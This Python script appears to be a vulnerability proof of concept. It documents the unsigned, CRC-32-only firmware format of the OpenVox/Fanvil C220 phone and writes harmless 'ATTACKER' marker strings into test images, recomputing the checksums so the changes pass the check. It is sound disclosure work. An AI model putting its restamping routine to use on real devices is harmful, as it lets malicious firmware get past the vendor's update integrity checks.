#!/usr/bin/env python3
"""OpenVox C220 (Fanvil OEM, 2.12.23.5.1) '.z' firmware image helper for B16-18.

Every integrity value in the package is a plain CRC-32 (reflected, poly 0xEDB88320, init 0xFFFFFFFF,
NO final xor = libota's "crc32_noinv") stored inside the package itself.  Nothing is signed: the
update chain (libota.so) only recomputes these CRCs, so anyone can re-stamp a modified package.

Layout of C220-unified-release-a001-a001-2.12.23.5.1-kavlT2025-11-26-11.08.37.z (0xca6a24 bytes, one packet):

  0x000  16   magic "+<_>)<(>*<&>^<%>"
  0x010  16   16 undocumented bytes (9065e9d3 12b87203 321c5272 8e917196) - not covered by any CRC
  0x02d   4   BE32 length - 0x40                     0x036  6  "01IMAG"   0x03c  4  product id "a001"
  0x040  0x20  "BINN=" header
  0x050   4   BE32 length - 0x60
  0x060  12  TypeHdr {magic=0x7d9f8001, type=0, crc32}        ota_CrcTypeHdr = crc32_noinv(first 8 B, words byte-swapped)
  0x06c  0x114 BinHdr = 12 x {crc32,size,id} BE (0x90), date[24] @+0x90, header crc @+0x110
                         ota_CrcBinHdr  = crc32_noinv(first 0x110 B, after ota_ntoh_BinHdr swapped the first 0x90 B)
  0x180  ... payload entries back to back, in table order:
             id 1  kernel   uImage, 0x508c1c   @0x180
             id 5  /customer SquashFS 0x266000 @0x508d9c
             id 8  LOGO     "SSTAR..DISP" 0xc88 @0x76ed9c
             id 11 /app     SquashFS 0x537000 @0x76fa24  (ends exactly at EOF)
             terminator entry {0xffffffff, 0, 12}

usage:
  zimg.py info <file.z>
  zimg.py make <vendor.z> <outdir>
        writes t1_vendor.z, t2_tampered_stale_crc.z, t3_tampered_restamped.z
"""
import hashlib
import os
import struct
import sys
import zlib

MAGIC = b'+<_>)<(>*<&>^<%>'
TYPE, BIN, DATA = 0x60, 0x6c, 0x180
BINHDR_LEN, NENT, HDR_CRC_OFF = 0x114, 12, 0x110
noinv = lambda b: zlib.crc32(b) ^ 0xFFFFFFFF
bswap = lambda b: b''.join(b[i:i + 4][::-1] for i in range(0, len(b), 4))
NAMES = {1: 'kernel', 5: '/customer', 8: 'LOGO', 11: '/app'}


def be(d, o):
    return struct.unpack('>I', d[o:o + 4])[0]


def entries(d):
    out, off = [], DATA
    for i in range(NENT):
        crc, size, nid = struct.unpack('>III', d[BIN + 12 * i: BIN + 12 * i + 12])
        if size == 0:
            out.append((i, None, 0, crc, nid))
            break
        out.append((i, off, size, crc, nid))
        off += size
    return out


def crcs(d):
    """All CRC32 fields as (name, field offset, value the vendor code recomputes), in check order."""
    res = [('TypeHdr.crc', TYPE + 8, noinv(bswap(d[TYPE:TYPE + 8]))),
           ('BinHdr.crc', BIN + HDR_CRC_OFF,
            noinv(bswap(d[BIN:BIN + NENT * 12]) + d[BIN + NENT * 12:BIN + HDR_CRC_LEN]))]
    for i, off, size, crc, nid in entries(d):
        if size:
            res.append(('entry%d(id %d %s).crc' % (i, nid, NAMES.get(nid, '?')), BIN + 12 * i, noinv(d[off:off + size])))
    return res


HDR_CRC_LEN = HDR_CRC_OFF


def restamp(d):
    """Recompute every CRC32 field the way libota.so checks them.  Entry CRC fields lie inside the
    bytes covered by the BinHdr CRC, so they are written first and the header CRCs last."""
    d = bytearray(d)
    for _, fld, val in crcs(d):
        if fld >= BIN and fld < BIN + NENT * 12 and fld != BIN + HDR_CRC_OFF:
            struct.pack_into('>I', d, fld, val)
    for name, fld, val in crcs(d):
        if not name.startswith('entry'):
            struct.pack_into('>I', d, fld, val)
    struct.pack_into('>I', d, 0x2d, len(d) - 0x40)
    struct.pack_into('>I', d, 0x50, len(d) - 0x60)
    return bytes(d)


def info(path):
    d = open(path, 'rb').read()
    print('file          %s (%d bytes, 0x%x)' % (os.path.basename(path), len(d), len(d)))
    print('sha256        %s' % hashlib.sha256(d).hexdigest())
    print('magic         %r  product id @0x3c=%r  "BINN" @0x40=%r' % (d[0:16], d[0x3c:0x40], d[0x40:0x44]))
    print('length fields @0x2d=0x%x (len-0x40)  @0x50=0x%x (len-0x60)' % (be(d, 0x2d), be(d, 0x50)))
    print('TypeHdr       magic=%08x type=%d' % (be(d, TYPE), be(d, TYPE + 4)))
    print('BinHdr date   %r' % d[0xfc:0x114].rstrip(b'\0'))
    ok = True
    for name, fld, val in crcs(d):
        st = be(d, fld)
        ok &= st == val
        print('  %-24s stored=%08x  computed=%08x  %s' % (name, st, val, 'OK' if st == val else 'MISMATCH'))
    for i, off, size, crc, nid in entries(d):
        if size:
            print('  entry%-2d id=%-3d off=0x%08x size=0x%08x first=%r' % (i, nid, off, size, d[off:off + 10]))
        else:
            print('  entry%-2d terminator crc=%08x size=0 id=%d' % (i, crc, nid))
    end = entries(d)[-1]
    last = max(e[1] + e[2] for e in entries(d) if e[2])
    print('end of last entry 0x%x == file length: %s' % (last, last == len(d)))
    print('RESULT: %s' % ('every CRC32 field matches' if ok else 'CRC32 MISMATCH'))
    _ = end


def make(src, outdir):
    os.makedirs(outdir, exist_ok=True)
    orig = open(src, 'rb').read()
    assert orig[0:16] == MAGIC and restamp(orig) == orig, 'vendor image does not round-trip'
    t = bytearray(orig)
    # (1) attacker edits the build date inside the BinHdr (header level)
    assert t[0xfc:0xfc + 24] == b'Wed Nov 26 11:08:36 2025'
    t[0xfc:0xfc + 24] = b'ATTACKER BUILD 2026-12-29 '[:24]
    # (2) attacker edits payload bytes: the display-logo entry (id 8) and the tail of the /app entry (id 11)
    ent = {e[4]: e for e in entries(orig) if e[2]}
    logo = ent[8][1]
    assert t[logo:logo + 5] == b'SSTAR'
    mark = b'ATTACKER-CONTROLLED LOGO!!'
    t[logo + 16:logo + 16 + len(mark)] = mark
    app = ent[11]
    used = struct.unpack('<Q', t[app[1] + 40:app[1] + 48])[0]          # SquashFS superblock bytes_used
    tail = app[1] + ((used + 15) & ~15)
    assert not any(t[tail:app[1] + app[2]]), 'expected zero padding at the end of the /app entry'
    mark = b'ATTACKER-CONTROLLED /app TAIL'
    assert len(mark) <= (app[1] + app[2]) - tail
    t[tail:tail + len(mark)] = mark
    assert len(t) == len(orig)
    t = bytes(t)
    files = {'t1_vendor.z': orig,
             't2_tampered_stale_crc.z': t,               # modified, CRC32 fields left as shipped
             't3_tampered_restamped.z': restamp(t)}      # modified, CRC32 fields recomputed
    for name, blob in files.items():
        with open(os.path.join(outdir, name), 'wb') as f:
            f.write(blob)
        diff = sum(1 for a, b in zip(orig, blob) if a != b) if len(orig) == len(blob) else -1
        print('%-28s %9d bytes  sha256=%s  bytes differing from vendor: %d' % (
            name, len(blob), hashlib.sha256(blob).hexdigest(), diff))
    print('restamp(vendor) == vendor:', restamp(orig) == orig)


if __name__ == '__main__':
    if len(sys.argv) >= 3 and sys.argv[1] == 'info':
        info(sys.argv[2])
    elif len(sys.argv) >= 4 and sys.argv[1] == 'make':
        make(sys.argv[2], sys.argv[3])
    else:
        sys.exit(__doc__)
